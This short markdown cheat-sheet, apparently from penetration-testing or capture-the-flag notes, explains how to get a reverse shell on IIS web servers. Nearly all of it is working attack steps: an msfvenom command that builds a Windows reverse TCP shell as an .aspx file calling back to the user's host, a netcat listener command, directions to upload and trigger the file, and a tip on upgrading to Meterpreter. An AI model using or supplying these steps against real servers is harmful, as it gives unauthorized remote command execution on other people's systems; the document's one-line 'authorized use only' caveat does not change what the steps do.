# ASPX Reverse Shell

Use this reverse shell in CTFs or authorized ethical hacking engagements only.

For IIS and other Windows web servers that execute `.aspx`. Generating the payload with msfvenom is the fast path, since a hand-written ASPX stager is long and error-prone.

## Usage
Build the payload on your local box with your IP and port.

```bash
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=PORT -f aspx -o shell.aspx
```

Start a netcat listener on any available port.

```bash
nc -lvnp PORT
```

Upload `shell.aspx` to the web root, then browse to it to fire the connection.

```
http://TARGET/shell.aspx
```

This returns a `cmd.exe` session. For a stable interactive upgrade, catch it with a Meterpreter handler instead of netcat, or pivot to a PowerShell shell from `Reverse PowerShell Shell.md`.
